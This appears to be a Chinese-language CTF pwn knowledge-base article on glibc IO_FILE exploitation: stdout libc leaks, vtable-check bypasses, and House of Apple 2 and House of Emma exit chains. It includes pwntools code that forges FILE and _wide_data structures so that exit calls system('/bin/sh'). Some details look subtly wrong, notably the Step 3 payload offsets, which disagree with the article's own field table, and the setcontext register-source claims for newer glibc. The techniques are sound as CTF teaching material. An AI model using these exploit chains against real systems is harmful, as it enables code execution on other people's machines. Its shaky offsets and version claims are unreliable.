---
title: CTF Pwn - IO_FILE 结构与 FSOP 利用
categories:
  - pwn
topics:
  - _IO_FILE
  - vtable
  - FSOP
  - house of apple 2
  - house of emma
  - stdout leak
  - _IO_list_all
  - wide data
signals:
  - 堆题但只有一次任意写
  - 能改 stdout/stderr 结构体
  - 程序退出或 fflush 时触发
  - glibc 2.35+ 无 __free_hook
  - 需要 exit 链而非栈迁移
load_when: 题目给出 malloc/free 菜单、能改写 libc 中 stdout/stderr 的字段，或 glibc ≥ 2.34 且常规 hook 已被移除时，用来规划 stdout 泄露与 FSOP 退出链。
---

# CTF Pwn - IO_FILE 结构与 FSOP 利用

> **适用版本**: glibc 2.23–2.42（重点 2.31 / 2.35 / 2.39 / 2.42），x86-64
> **最后更新**: 2026-12-14
> **覆盖**: `_IO_FILE` 字段偏移、`_IO_vtable_check` 与合法 vtable 范围、stdout 泄露、`_IO_flush_all_lockp` 退出链、House of Apple 2 的 `_wide_data` 路线、House of Emma 与 `setcontext`、2.34 后 hook 移除的影响
> **参考**: how2heap、glibc libio 源码、CTF Wiki、libc-database
> **边界**: 纯堆布局（tcache/unsorted bin 攻击）见 `knowledge/pwn-glibc-242-heap-fsop.md`；`_wide_data` vtable 的完整伪造示例见 `knowledge/pwn-fsop-wide-vtable.md`

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 什么时候该想到 FSOP

| 信号 | 含义 | 为什么指向 FSOP |
| --- | --- | --- |
| 只有一次任意写 | 写不了 hook、写不了栈 | 改 `_IO_list_all` 或 stdout 一个指针就够 |
| 能改 stdout/stderr | 有 libc 地址可写 | stdout 结构在 libc，泄露/劫持都走它 |
| 程序 `exit`/`return` 后崩 | 退出时 `_IO_flush_all_lockp` 遍历 | 触发点天然存在 |
| glibc ≥ 2.34 | `__free_hook`/`__malloc_hook` 已删 | 只剩 IO 链与 `exit_funcs` |
| 有 `setcontext` 可用 | libc 里有 | House of Emma 的终点 |

### 首轮确认

```bash
checksec ./chall
./libc.so.6 2>/dev/null | head -1        # 或 strings libc.so.6 | grep "GNU C Library"
python3 -c "from pwn import *; e=ELF('./chall'); print(hex(e.symbols.get('stdout',0)))"
```

```python
from pwn import *
libc = ELF("./libc.so.6")
print(hex(libc.symbols["_IO_2_1_stdout_"]))
print(hex(libc.symbols["_IO_list_all"]))
print(hex(libc.symbols["system"]))
```

### 路线选择

| 条件 | 首选 | 备选 |
| --- | --- | --- |
| 能改 stdout 且能再次交互 | stdout 泄露 libc | unsorted bin 泄露 |
| 只能改一个指针 | 改 `_IO_list_all` | 改 stdout 的 vtable |
| 有 `setcontext` 且能控 rdi | House of Emma | SROP |
| 无 `setcontext` 或不想 ROP | House of Apple 2 | `_IO_str_jumps` 老链 |
| glibc ≥ 2.37 | Apple 2/Emma | 注意 vtable 校验未变 |

`**为什么这么排**`：这张表按「写入能力」排序——能改多少字节决定能走哪条链。一次任意写只能改一个指针时，`_IO_list_all` 最省；能改整个 FILE 结构时，stdout 泄露 + Apple 2 最稳；`setcontext` 路线要求控制 `rdi`（即 `ucontext` 地址），门槛最高但通用性最好。把「写入能力」放第一列，是因为它比 glibc 版本更能决定可行性。

## 核心知识点

### 1. `_IO_FILE` 的字段与偏移

x86-64 下 `_IO_FILE`（`struct _IO_FILE`）固定布局，`_IO_2_1_stdout_` 就是它的实例：

| 偏移 | 字段 | 泄露/利用中的用途 |
| --- | --- | --- |
| 0x00 | `_flags` | 控制读写模式（`0xfbad1800` 是经典泄露值） |
| 0x08 | `_IO_read_ptr` | 读指针 |
| 0x10 | `_IO_read_end` | 读结束 |
| 0x18 | `_IO_read_base` | 读缓冲基址 |
| 0x20 | `_IO_write_base` | 写缓冲起（泄露起点） |
| 0x28 | `_IO_write_ptr` | 写缓冲当前（泄露终点） |
| 0x30 | `_IO_write_end` | 写缓冲结束 |
| 0x38 | `_IO_buf_base` | 缓冲基址 |
| 0x40 | `_IO_buf_end` | 缓冲结束 |
| 0x68 | `_chain` | `_IO_list_all` 链表 next |
| 0x70 | `_fileno` | 文件描述符 |
| 0x88 | `_lock` | 锁指针（`_IO_flush_all_lockp` 会解引用） |
| 0x90 | `_offset` | 文件偏移 |
| 0xa0 | `_wide_data` | 宽字符数据指针（Apple 2 的核心） |
| 0xc0 | `_mode` | 0 表示字节流（flush 条件之一） |
| 0xd8 | `vtable` | 指向 `_IO_file_jumps` 等 |

**版本差异**：2.23 的 `_IO_FILE` 也是 0xd8 字节 + vtable，但 2.34 起 `_IO_FILE` 里 `_lock` 的类型从 `_IO_lock_t*` 变成 `_IO_lock_t`（部分构建），偏移不变；2.35+ 的 `_IO_2_1_stdout_` 之前的 `_IO_stdfile_*_lock` 布局不变。真正会变的是 libc 里各符号的绝对地址，偏移相对结构体是稳定的。

`_flags` 的位定义：`_IO_MAGIC`(0xFBAD0000)、`_IO_NO_WRITES`(0x8)、`_IO_CURRENTLY_PUTTING`(0x800)、`_IO_IS_APPENDING`(0x1000)。泄露时把 `_flags` 设成 `0xfbad1800`（magic + `_IO_CURRENTLY_PUTTING`），再配合 `_IO_write_base=0`、`_IO_write_ptr=大值`，`fflush` 就会把从 0 到 `write_ptr` 的内容写出去。

**为什么用 stdout 而不是 stderr**：stdout 的 `_IO_write_base`/`_IO_write_ptr` 在正常输出后不重置（缓冲仍在），改小 `write_base` 能多泄露；stderr 是无缓冲的，每次写都直接落到 fd，缓冲区字段不稳定。stdin 没有写缓冲，只能读。

**结构体大小的核对**：`sizeof(struct _IO_FILE)` 在 x86-64 是 0xd8，加上 vtable 指针就是 0xe0；`_IO_2_1_stdout_` 与 `_IO_2_1_stdin_` 的间距等于结构体大小（含对齐），用 `_IO_2_1_stdout_ - _IO_2_1_stdin_` 能反推是否加了填充。伪造时宁可多留 0x20 字节，避免相邻字段被踩。

### 2. `_IO_vtable_check` 与合法 vtable 范围

2.24 起 glibc 加了 vtable 校验：

```c
/* libio/vtable.c */
static inline void IO_validate_vtable(const struct _IO_jump_t *vtable) {
    uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
    uintptr_t ptr = (uintptr_t)vtable;
    uintptr_t offset = ptr - (uintptr_t)__start___libc_IO_vtables;
    if (__glibc_unlikely(offset >= section_length))
        _IO_vtable_check();   /* 不在合法段 → abort */
}
```

要点：

- **合法 vtable 是 libc 里 `__libc_IO_vtables` 段内的常量**：`_IO_file_jumps`、`_IO_wfile_jumps`、`_IO_str_jumps`、`_IO_mem_jumps` 等。直接伪造一个 vtable 指针会被 `abort`。
- **`_IO_vtable_check` 的实现**：若程序有 `_dl_open_hook`（dlopen 过的库）走 `_IO_vtable_check`，否则直接 `__libc_fatal("Fatal error: glibc detected an invalid stdio handle")`。2.35 后行为一致。
- **`_IO_wfile_jumps` 是「后门」**：它的 `__doallocate` 会通过 `_wide_data->_wide_vtable` 间接调用，而 `_wide_vtable` **不在校验范围内**——这是 House of Apple 2 的根因。
- **`_IO_str_jumps`** 在 2.28+ 被移除/改写（`_IO_str_overflow` 不再调用 `free`/`malloc` 的旧语义），老 `_IO_str_jumps` 链在 2.31 之后不可用。
- **`_IO_file_jumps` + 覆盖 `_IO_file_overflow`** 不可行：`_IO_file_jumps` 在只读段，改不了。

**校验的检查点**：`_IO_OVERFLOW`/`_IO_UNDERFLOW`/`_IO_XSPUTN` 等宏在调用前都会 `IO_validate_vtable`；但 `_IO_WDOALLOCATE`（宽字符）不校验。所以「改成非法 vtable 直接调用」全部失败，唯一入口是「合法 vtable + 被它间接调用的未校验指针」。

**`__libc_IO_vtables` 段的边界**：`__start___libc_IO_vtables` 是段起始符号，`__stop___libc_IO_vtables` 是结束符号，两者都在 libc 的只读数据区。做题时可以用 `readelf -s libc.so.6 | grep __libc_IO_vtables` 拿到偏移，再据此判断「我写的 vtable 指针是否落在段内」——落在段内就意味着校验通过，而段内所有表都是 libc 预置的常量，不能改内容。

**2.24 之前的差异**：没有 `_IO_vtable_check`，直接把 `vtable` 指向堆上伪造表即可调用；2.24–2.27 的 `IO_validate_vtable` 只检查「是否落在段内」，2.28 之后逻辑基本不变。所以「伪造 vtable 直调」只在 2.23 及更早有效，这正是老 writeup 与 2.35 题不兼容的根源。

**`_dl_open_hook` 分支**：若程序 `dlopen` 过库，`_IO_vtable_check` 会走 `_dl_open_hook` 的 `__libc_dlopen`/`dlsym` 路径而不是直接 fatal，此时非法 vtable 的后果可能是「调用一个随机地址」而不是 abort；CTF 里少见，但遇到「改了 vtable 没 abort 却崩溃」时值得怀疑这条分支。

### 3. stdout 泄露：字段组合与触发

最小改动集：

| 字段 | 值 | 作用 |
| --- | --- | --- |
| `_flags` | `0xfbad1800` | magic + putting |
| `_IO_write_base` | `0` 或 `&_IO_2_1_stdout_ - 0x??` | 泄露起点 |
| `_IO_write_ptr` | 足够大（如 `0x7fffffffffff`） | 泄露终点 |
| `_IO_read_end` | 同上（部分版本需要） | 让 `_IO_do_write` 认为有数据 |

改完后调用 `fflush(stdout)`（或让程序 `printf` 一次）触发 `_IO_file_overflow` → `_IO_do_write` → `write(1, write_base, write_ptr - write_base)`。

**为什么 `write_base = 0` 能泄露**：`_IO_do_write` 不检查地址合法性，直接把 `write_base` 起的 `write_ptr - write_base` 字节交给 `write` 系统调用；内核只校验用户地址可读，libc 的 `_IO_2_1_stdout_` 前面是 `_IO_2_1_stdin_`/`stderr` 与大量 libc 数据，读到的是真实内存。实际题目里通常把 `write_base` 设成某个已知 libc 符号附近（如 `_IO_2_1_stdout_ & ~0xfff`），避免一次读太多触发 `EFAULT`。

**触发顺序的坑**：`_IO_file_overflow` 里会先检查 `_IO_write_ptr >= _IO_write_end` 才走 `_IO_do_write`；若 `write_end` 没设大，程序会先 `malloc` 新缓冲再写，泄露的是新缓冲（全 0）。所以 `_IO_write_end` 也要设成不小于 `write_ptr`，或者直接把 `_IO_write_ptr` 设到 `write_end` 之前。

**泄露后的复原**：把 `_flags`/`write_base`/`write_ptr`/`write_end` 改回原值（从泄露出的 libc 数据里读回），否则后续 `printf` 会重复输出或崩溃；很多题在泄露后还要继续交互，这一步不能省。

**泄露长度的选择**：`write_ptr - write_base` 太大时，`write` 可能因跨出可读页返回 `EFAULT`，导致「部分泄露」；稳妥做法是 `write_base = _IO_2_1_stdout_ & ~0xfff`、`write_ptr = write_base + 0x1000`，一页之内一定可读且包含 libc 指针。若只想要 `_IO_2_1_stdout_` 自身地址，可以 `write_base = &_IO_2_1_stdout_ - 0x10`、`write_ptr = &_IO_2_1_stdout_ + 0x8`，输出 0x18 字节即可，副作用最小。

**为什么 `_flags` 必须是 0xfbad1800**：`_IO_file_overflow` 会检查 `_IO_CURRENTLY_PUTTING`（0x800），没置位时它会先把当前缓冲 `_IO_do_write` 掉再调整指针，可能把你设的 `write_base` 冲掉；置位后直接走「已处于 put 模式」的分支，字段按你的值生效。`magic` 位（`0xfbad0000`）则用于 `_IO_validate_vtable` 之外的完整性检查，缺了会触发 `_IO_ferror` 相关的断言。

**stdout 之外的选择**：`_IO_2_1_stderr_` 也可以用，但 stderr 通常无缓冲，字段在每次写后重置，需要先 `setvbuf` 或找程序里 `fprintf(stderr, ...)` 的时机；stdin 只读，不能用于泄露。题目若只给「写 stdin 结构」的能力，改走 `_IO_2_1_stdin_` 的 `_IO_buf_base` 也能泄露，但触发条件是下一次 `scanf`/`fgets` 读入，不如 stdout 可控。

### 4. `_IO_flush_all_lockp` 与退出链

`exit()` 会调用 `_IO_cleanup` → `_IO_flush_all_lockp`，后者遍历 `_IO_list_all` 链表：

```c
for (fp = _IO_list_all; fp != NULL; fp = fp->_chain) {
    if (fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
        _IO_OVERFLOW(fp, EOF);
}
```

所以伪造一个 fp 并挂到链表上，退出时就会调用 `fp->vtable->__overflow(fp, EOF)`。

**挂链的三种方式**：

1. **改 `_IO_list_all`**：直接把链表头指向伪造的 fp（需要写 libc 符号，通常配合任意写）。
2. **改现有 fp 的 `_chain`**：把 `_IO_2_1_stdout_._chain` 指向伪造 fp（stdout 在链上，退出时会走到）。
3. **改 stdout 自身**：不挂新节点，直接把 `_IO_2_1_stdout_` 的字段改成「满足条件 + vtable 合法 + 间接调用可控」。

**`_lock` 的坑**：`_IO_flush_all_lockp` 在遍历时会 `_IO_flockfile(fp)`，即对 `fp->_lock` 指向的 `_IO_lock_t` 加锁；伪造 fp 的 `_lock` 必须指向**可写且当前为 0** 的内存，否则 `pthread_mutex_lock` 会死锁或崩。常用技巧：把 `_lock` 指到 `_IO_2_1_stdout_` 附近已知为零的区域，或指向伪造 fp 自身某个全零字段。

**`_mode` 与 `_flags` 的组合**：`_mode <= 0` 是「字节流」；若 `_mode > 0` 会走宽字符 overflow（Apple 2 的另一条路）。`_flags` 里不能有 `_IO_NO_WRITES`，否则 overflow 直接返回。

**遍历的终止条件**：`_IO_list_all` 是全局指针，初始指向 `_IO_2_1_stderr_`（链上依次是 stderr → stdout → stdin）；遍历在 `fp == NULL` 时结束。若伪造节点插在链表中间而 `_chain` 是野指针，遍历到它之后会继续解引用野指针崩溃——所以伪造节点的 `_chain` 必须显式置 0（或指向另一个合法节点）。

**`_IO_flush_all_lockp` 的第二个参数**：它的调用来自 `_IO_cleanup`，传入 `0`（不锁）；来自 `fflush(NULL)` 时也走同一函数。有些题在 `exit` 之前先调 `fflush(NULL)`，触发更早，这时 `_lock` 的处理不同（不锁 → `_lock` 可以为 NULL），但不要依赖这一点，按「必须可写零区」准备最稳。

**`_IO_OVERFLOW` 的返回值被忽略**：即使 `__overflow` 返回 `EOF`，遍历也会继续；所以伪造节点执行完 `system` 后返回、程序继续 flush 其它节点，通常不会立刻崩——这给了「`system("/bin/sh")` 里交互」的时间窗口。若 `system` 阻塞在 shell 上，遍历就停在那里，正好。

### 5. House of Apple 2：`_wide_data` 路线

核心：让合法 vtable `_IO_wfile_jumps` 的 `__overflow` 走到 `_IO_wdoallocbuf`，后者通过**未校验**的 `_wide_data->_wide_vtable` 调用 `__doallocate`。

```c
/* libio/wfileops.c */
int _IO_wfile_overflow(FILE *f, wint_t wch) {
    if (f->_wide_data->_IO_write_base == 0) {
        _IO_wdoallocbuf(f);          /* → _IO_WDOALLOCATE(f) */
        ...
    }
}
void _IO_wdoallocbuf(FILE *fp) {
    if (fp->_wide_data->_IO_write_base == 0)
        _IO_WDOALLOCATE(fp);          /* fp->_wide_data->_wide_vtable->__doallocate(fp) */
}
```

构造步骤：

| 对象 | 字段 | 值 |
| --- | --- | --- |
| 伪造 FILE | `_flags` | 0（无 `_IO_NO_WRITES`） |
| | `_mode` | 0 |
| | `_IO_write_ptr` | > `_IO_write_base`（进 flush） |
| | `_lock` | 可写零区 |
| | `_wide_data` | 指向伪造的 `_IO_wide_data` |
| | `vtable` | `_IO_wfile_jumps`（合法！） |
| 伪造 `_IO_wide_data` | `_IO_write_base` | 0（触发 `_IO_wdoallocbuf`） |
| | `_wide_vtable` | 指向伪造的宽 vtable |
| 伪造宽 vtable | `__doallocate` | `system` |

触发后调用链：`_IO_OVERFLOW` → `_IO_wfile_overflow` → `_IO_wdoallocbuf` → `_IO_WDOALLOCATE(fp)` → `system(fp)`。此时 `rdi = fp`，所以伪造 FILE 的开头写成 `"/bin/sh\0"` 就能直接拿 shell。

**`_IO_wide_data` 的偏移**：`_wide_vtable` 在 `_IO_wide_data` 的 0xe0 处（`_IO_write_base` 在 0x18 附近，`_IO_buf_base`/`_IO_buf_end` 在 0x30/0x38）。伪造时不必精确，只要 `_wide_data->_IO_write_base == 0` 且 `_wide_data + 0xe0` 处的指针指向可控内存即可。

**为什么 `_flags` 要设 0 而不是 `0xfbad1800`**：`_IO_wfile_overflow` 会检查 `_IO_CURRENTLY_PUTTING`；设 0 让它走「需要分配缓冲」的分支，才会调 `_IO_wdoallocbuf`。

**`_mode > 0` 的变体**：把 `_mode` 设为 1，`_IO_flush_all_lockp` 会走 `_IO_wfile_overflow` 的另一分支，同样进 `_IO_wdoallocbuf`；两种写法等价，按题目可控字段选。

**`_wide_data` 的另一个条件**：`_IO_wfile_overflow` 进入前会检查 `f->_wide_data != NULL`，且 `_wide_data->_IO_write_base == 0`；有些版本还要求 `_wide_data->_IO_write_ptr == _wide_data->_IO_write_base`（即「空缓冲」）。伪造时把 `_IO_write_base`/`_IO_write_ptr` 都填 0 最省事，同时保证 `_wide_vtable` 有效——三个字段一起对齐，比单独满足某一个条件更稳。

**为什么不直接改 `_IO_wfile_jumps` 的 `__doallocate`**：`_IO_wfile_jumps` 在只读段，内容是常量，改不了；Apple 2 的巧妙之处在于「用合法的表，走它内部对 `_wide_vtable` 的间接调用」，把可控点从只读段转移到堆上。

### 6. House of Emma 与 `setcontext`

Emma 的目标不是 `system`，而是 `setcontext`：让 `_wide_data` 本身冒充 `ucontext_t`，通过 `__doallocate` 调 `setcontext+61`，从而恢复一整组寄存器（含 `rsp`/`rip`）执行 ROP。

`setcontext+61` 的读寄存器偏移（x86-64，glibc 2.31–2.42 一致）：

| `ucontext` 偏移 | 寄存器 |
| --- | --- |
| 0x28 | r8 |
| 0x30 | r9 |
| 0x38 | r10 |
| 0x40 | r11 |
| 0x48 | r12 |
| 0x50 | r13 |
| 0x58 | r14 |
| 0x60 | r15 |
| 0x68 | rdi |
| 0x70 | rsi |
| 0x78 | rbp |
| 0x80 | rbx |
| 0x88 | rdx |
| 0x90 | rax |
| 0x98 | rcx |
| 0xa0 | rsp |
| 0xa8 | rip |

所以 Emma 的构造是：伪造 `_wide_data` 同时充当 `ucontext_t`，在 0xa0/0xa8 写入 ROP 栈与 `ret` gadget，`__doallocate` 填 `setcontext+61`；触发时 `rdi` 指向 `_wide_data`，`setcontext` 从该结构读寄存器，`rip` 跳到 `ret`，`rsp` 指向准备好的链。

**`setcontext` 的版本细节**：2.29 之前 `setcontext` 从 `rdi` 指向的 `ucontext` 读；2.29+ 仍如此，但 `setcontext+61` 附近多了 `rdx` 检查（`[rdi+0xa0] == 0` 时走 `SIGRETURN` 分支），所以 `rsp` 必须非零。`swapcontext` 不可用于此路线（它有额外的 `rt_sigprocmask`）。

**与 Apple 2 的选择**：Apple 2 只需要「一个函数指针 + rdi 可控」，适合「只能改 FILE 附近」的题；Emma 需要「一整块可控内存当 ucontext」，适合「堆上有大块可控数据」的题。两者共用 `_wide_data` 入口，区别只是 `__doallocate` 填 `system` 还是 `setcontext+61`。

**Emma 的栈布局**：`setcontext+61` 只做「从 rdi 指向的结构加载寄存器」；要执行 ROP，需要在 `rsp` 指向的地址上预先放好链，且 `rip` 指向 `ret`/`pop rdi; ret` 之类的入口。常见的做法是把 ucontext 与 ROP 链放在同一块堆内存：`ucontext + 0xa0 = chain_addr`、`ucontext + 0xa8 = ret_gadget`，链紧跟其后。`setcontext` 还会读 `[rdi+0x28]`–`[rdi+0x98]` 的一组寄存器，填 0 即可（它们只是被加载，不参与跳转）。

**为什么叫「Emma」**：它利用的是 `_IO_wfile_jumps` 的 `__seekoff`/`__doallocate` 间接调用，与 Apple 2 的 `__overflow` 路径并列；两者都绕过了 `_IO_vtable_check`，却又不依赖 `_IO_str_jumps`。名字并不重要，重要的是记住「`_wide_data` 里的 `_wide_vtable` 是唯一未校验的间接调用点」。

**`setcontext` 的替代入口**：`swapcontext`、`getcontext`、`makecontext` 都不用于此类链（各自有额外的信号/参数处理）；`setcontext+61` 是经过验证的偏移，但不同发行版的构建（如 glibc 2.39 的 Ubuntu 补丁）可能微调，落地前用 `objdump -d libc.so.6 | grep -A30 "<setcontext>"` 核对 `mov rsp,[rdi+0xa0]` 的位置。

### 7. 时效性：版本窗口与失效分层

- **2.24（2017-08）**：引入 `_IO_vtable_check`，伪造 vtable 直调失效；老 `_IO_str_jumps`/`_IO_file_jumps` 覆盖链全部作废。
- **2.28（2018-08）**：`_IO_str_overflow` 改写，`_IO_str_jumps` 不再调用 `free`/`malloc`，老的「str_jumps + 改写函数指针」链失效。
- **2.31（2020-02）**：`setcontext` 的 `rdi` 偏移确定为 0x68 系列；Apple 2/Emma 在此版本上成熟。
- **2.34（2021-08）**：删除 `__free_hook`/`__malloc_hook`，`exit_funcs` 改为指针保护（`PTR_MANGLE`），FSOP 成为主要退出链。
- **2.35（2022-02）**：`_IO_vtable_check` 行为不变，`_wide_data` 路径仍不校验；Ubuntu 22.04 默认版本，Apple 2 大量出现。
- **2.37–2.39（2023–2024）**：`_IO_wfile_overflow` 逻辑未变；`_IO_wdoallocbuf` 仍调 `_wide_vtable->__doallocate`；新题多在此区间。
- **2.42（2025）**：仍未恢复 hook；`exit_funcs` 的 mangling 与 `pointer_guard` 更严；FSOP 依旧是主路线。
- **已失效的旧结论**：①「改 vtable 指向堆上假表就能调」——2.24 后 abort；②「`_IO_str_jumps` 万能」——2.28 后失效；③「`__free_hook` 覆盖」——2.34 删除；④「`_mode` 必须 >0」——Apple 2 用 0 也行。
- **当前 CTF 主流**：glibc 2.31/2.35 的 Apple 2（题量大、模板成熟）、2.39 的 Emma + SROP、以及「只能改一个指针」时的 `_IO_list_all` 挂链。

## 攻击链与解题流程

### Step 1：确认 libc 版本与可控面

**前置条件**：拿到二进制与 libc；有堆分配/编辑/释放菜单。

**命令**：

```bash
checksec ./chall
strings -a libc.so.6 | grep -m1 "GNU C Library"
python3 -c "from pwn import *; l=ELF('./libc.so.6'); print(hex(l.symbols['_IO_2_1_stdout_']), hex(l.symbols['system']))"
```

**预期输出**：`GNU C Library (Ubuntu GLIBC 2.35-0ubuntu3.x)`；符号地址打印正常。

**失败分支**：① 无 libc 文件 → 用 `libc-database` 按末尾 3 位偏移匹配；② 静态链接 → 没有 libc 符号，转 `exit_funcs`/`__run_exit_handlers`；③ 版本识别失败 → 从 `malloc`/`free` 的行为反推（2.31 有 tcache key，2.34 无 hook）。

### Step 2：泄露 libc 基址

**前置条件**：能写 stdout 结构或读 unsorted bin。

**命令**：

```python
from pwn import *
p = process("./chall")
# 假设 edit 能改 stdout 的 _flags 与 write_base/write_ptr
edit(stdout_addr, p64(0xfbad1800) + p64(0) * 3 + p64(0) + p64(0x7fffffffffff))
p.recvuntil(b"\x00" * 8)
leak = u64(p.recv(8))
libc_base = leak - libc.symbols["_IO_2_1_stdout_"]
```

**预期输出**：泄露出的指针落在 `0x7f...`，减去 `_IO_2_1_stdout_` 偏移得到页对齐基址。

**失败分支**：① 泄露全 0 → `write_end` 没设大，走了 malloc 分支；② 程序崩 → `_lock`/`_mode` 被破坏；③ 只泄露几个字节 → 用 `recvuntil` 对齐，或多轮微调 `write_base`。

### Step 3：伪造 FILE 与 `_wide_data`

**前置条件**：有可控堆块（大小足够放 FILE + wide_data + vtable）。

**命令**：

```python
fake = heap_base + 0x100
payload = b"/bin/sh\x00" + p64(0)             # _flags
payload += p64(0) * 3                          # read 指针
payload += p64(0) + p64(1)                     # write_base < write_ptr
payload += p64(0) * 9
payload += p64(0)                              # _lock（可写零区）
payload += p64(0)                              # _offset
payload += p64(fake + 0x100)                   # _wide_data
payload += p64(0) * 4
payload += p64(0)                              # _mode
payload += p64(libc.symbols["_IO_wfile_jumps"] + libc_base)  # vtable
# wide_data
payload += p64(0) * 3 + p64(0)                 # _IO_write_base = 0
payload += p64(0) * 20
payload += p64(fake + 0x200)                   # _wide_vtable
payload += p64(libc_base + libc.symbols["system"])  # __doallocate
```

**预期输出**：结构布局与第 5 节表格一致；`_lock` 指向可写零区。

**失败分支**：① `_lock` 不可写 → 退出时死锁；② `_wide_data->_IO_write_base` 非 0 → 不走 `_IO_wdoallocbuf`；③ vtable 不在合法段 → abort（必须用 `_IO_wfile_jumps`）。

### Step 4：挂链并触发退出

**前置条件**：有任意写或能改 `_chain`。

**命令**：

```python
# 方式 A：改 _IO_list_all
write(libc_base + libc.symbols["_IO_list_all"], p64(fake))
# 方式 B：改 stdout 的 _chain
write(libc_base + libc.symbols["_IO_2_1_stdout_"] + 0x68, p64(fake))
p.sendline(b"5")   # 触发 exit
```

**预期输出**：程序退出时执行 `system("/bin/sh")`，拿到 shell。

**失败分支**：① 无输出直接 EOF → 链没走通，检查 `_mode`/`write_ptr > write_base`；② 段错误在 `_IO_flush_all_lockp` → `_lock` 或 `_chain` 非法；③ 执行了 `system` 但参数错 → `fake` 开头不是 `"/bin/sh"`。

### Step 5：稳定性验证与远程

**前置条件**：本地打通；有远程实例。

**命令**：

```bash
python3 exp.py
# 远程
python3 exp.py REMOTE
```

**预期输出**：本地/远程都返回 shell，`cat flag` 成功。

**失败分支**：① 本地通远程不通 → libc 版本不同，换 `libc-database` 匹配；② 远程堆地址不同 → 泄露堆基址或改用相对偏移；③ 偶发失败 → `_lock` 指向的区域被后续分配覆盖，换稳定零区；④ 远程 shell 无回显 → `system("/bin/sh")` 的 stdin/stdout 可能被题目重定向，改用 `system("sh -c 'cat flag > /tmp/x'")` 或反弹。

提交前用同一脚本连跑 5 次，确认不是「首次成功、二次因堆状态变化失败」的假稳定：FSOP 依赖的 `_lock`/`_chain` 区域若被程序后续 `malloc` 复用，第二次触发就会走到别处。

## 常见变体与绕过

- **只能改 `_IO_list_all`**：伪造 fp 挂在链表头，注意 `_chain` 置 0。
- **只能改 stdout 字段**：不挂新节点，直接让 stdout 自己 overflow。
- **`_flags` 有 `_IO_NO_WRITES`**：先清掉该位再触发。
- **`_lock` 不可控**：指向 `_IO_stdfile_1_lock`（stdout 自带锁）。
- **无 `system` 可用**：`__doallocate` 填 `setcontext+61`，走 Emma/SROP。
- **有 `setcontext` 但 rdi 不可控**：Apple 2 的 `rdi=fp` 天然可控。
- **2.34+ 无 hook**：放弃 hook，直接 FSOP。
- **静态链接**：`_IO_list_all` 符号在二进制里，按偏移改。
- **`exit` 被 patch**：改走 `__run_exit_handlers` 或 `abort` 路径。
- **有沙箱（seccomp）**：`system` 不可用，换 `open/read/write` ROP。
- **`_IO_wfile_jumps` 不可写**：它是只读常量，只能引用不能改。
- **堆地址随机**：泄露 heap base 或把伪结构放在 libc 可写段。

## 工具与脚本模板

- **how2heap**：FSOP/Apple 2 的参考代码。
- **pwntools**：`ELF`/`process`/`remote`/`p64`。
- **pwndbg**：`vis_heap_chunks`、`b *_IO_flush_all_lockp`。
- **libc-database**：按泄露偏移匹配 libc 版本。
- **one_gadget**：备选终点（受约束多，优先 FSOP）。
- **ROPgadget**：找 `setcontext` 后的 `ret`。
- **gdb + `p *_IO_2_1_stdout_`**：核对字段偏移。
- **`glibc` 源码**：确认 `_IO_wdoallocbuf` 的调用条件。
- **`seccomp-tools`**：确认沙箱限制。
- **`patchelf`**：切换题目 libc。
- **`checksec`**：确认 RELRO/PIE。
- **`xxd`/`strings`**：快速看 libc 版本串。

```python
#!/usr/bin/env python3
"""只读打印 IO_FILE 关键字段偏移，便于核对伪造结构。
用法: python io_offsets.py libc.so.6
"""
import sys

from pwn import ELF, p64

FIELDS = [
    ("_flags", 0x00), ("_IO_read_ptr", 0x08), ("_IO_read_end", 0x10),
    ("_IO_read_base", 0x18), ("_IO_write_base", 0x20), ("_IO_write_ptr", 0x28),
    ("_IO_write_end", 0x30), ("_IO_buf_base", 0x38), ("_IO_buf_end", 0x40),
    ("_chain", 0x68), ("_fileno", 0x70), ("_lock", 0x88), ("_offset", 0x90),
    ("_wide_data", 0xa0), ("_mode", 0xc0), ("vtable", 0xd8),
]


def main(path):
    libc = ELF(path, checksec=False)
    print("size of _IO_FILE:", hex(libc.symbols["_IO_2_1_stdout_"] - libc.symbols["_IO_2_1_stdin_"]))
    for name, off in FIELDS:
        print(f"{name:16s} +{off:#04x}")
    for sym in ("_IO_2_1_stdout_", "_IO_list_all", "_IO_wfile_jumps", "system"):
        print(f"{sym:20s} {hex(libc.symbols[sym])}")


if __name__ == "__main__":
    main(sys.argv[1])
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 伪造 vtable 直调 | abort `invalid stdio handle` | 用 `_IO_wfile_jumps` 合法表 |
| `_lock` 指向不可写 | 退出时死锁 | 指向可写零区 |
| `write_end` 小于 `write_ptr` | 泄露全 0 | 设大 `write_end` |
| 忘 `_mode=0` | 不进 flush | 置 0 |
| `_flags` 带 `_IO_NO_WRITES` | overflow 直接返回 | 清该位 |
| `_wide_data+0xe0` 未控 | 跳到野指针 | 显式填 `_wide_vtable` |
| 伪造结构在栈上 | 退出时已失效 | 放堆/libc 可写段 |
| 2.28+ 用 `_IO_str_jumps` | 不触发 | 换 Apple 2 |
| `setcontext` 偏移记错 | 寄存器全乱 | 按 0x68/0xa0/0xa8 表 |

## 进阶方向

- `_IO_wfile_seekoff` 路线的 House of Emma 变体。
- `exit_funcs` 的 `PTR_MANGLE` 与 `pointer_guard` 泄露。
- `_IO_cookie_jumps` 与 `_IO_cookie_file` 的利用。
- 2.39+ 的 `_IO_wfile_underflow` 差异。
- 静态链接与 musl 的 IO 结构差异。
- 沙箱下的 FSOP + ORW ROP 组合。

## 参考来源

- [how2heap](https://github.com/shellphish/how2heap) — 访问于 2026-12-14
- [glibc 源码](https://sourceware.org/git/?p=glibc.git) — 访问于 2026-12-14
- [CTF Wiki：IO_FILE](https://ctf-wiki.org/pwn/linux/user-mode/io-file/introduction/) — 访问于 2026-12-14
- [libc-database](https://github.com/niklasb/libc-database) — 访问于 2026-12-14
- [glibc 2.35 Release Notes](https://sourceware.org/glibc/wiki/Release/2.35) — 访问于 2026-12-14
- [pwndbg](https://github.com/pwndbg/pwndbg) — 访问于 2026-12-14
